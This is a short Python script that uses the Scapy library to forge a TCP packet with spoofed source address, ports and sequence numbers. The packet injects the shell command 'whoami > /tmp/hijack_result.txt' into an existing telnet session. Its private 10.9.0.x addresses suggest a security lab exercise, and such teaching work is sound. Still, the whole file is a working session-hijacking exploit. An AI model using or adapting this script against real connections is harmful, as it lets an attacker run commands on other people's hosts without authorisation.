#!/usr/bin/env python3
from scapy.all import *

ip = IP(src="10.9.0.6", dst="10.9.0.7")

tcp = TCP(
    sport=59508,
    dport=23,
    flags="A",
    seq=3050342298,
    ack=1175026445
)

data = "whoami > /tmp/hijack_result.txt\n"

pkt = ip/tcp/data

ls(pkt)
send(pkt, verbose=0)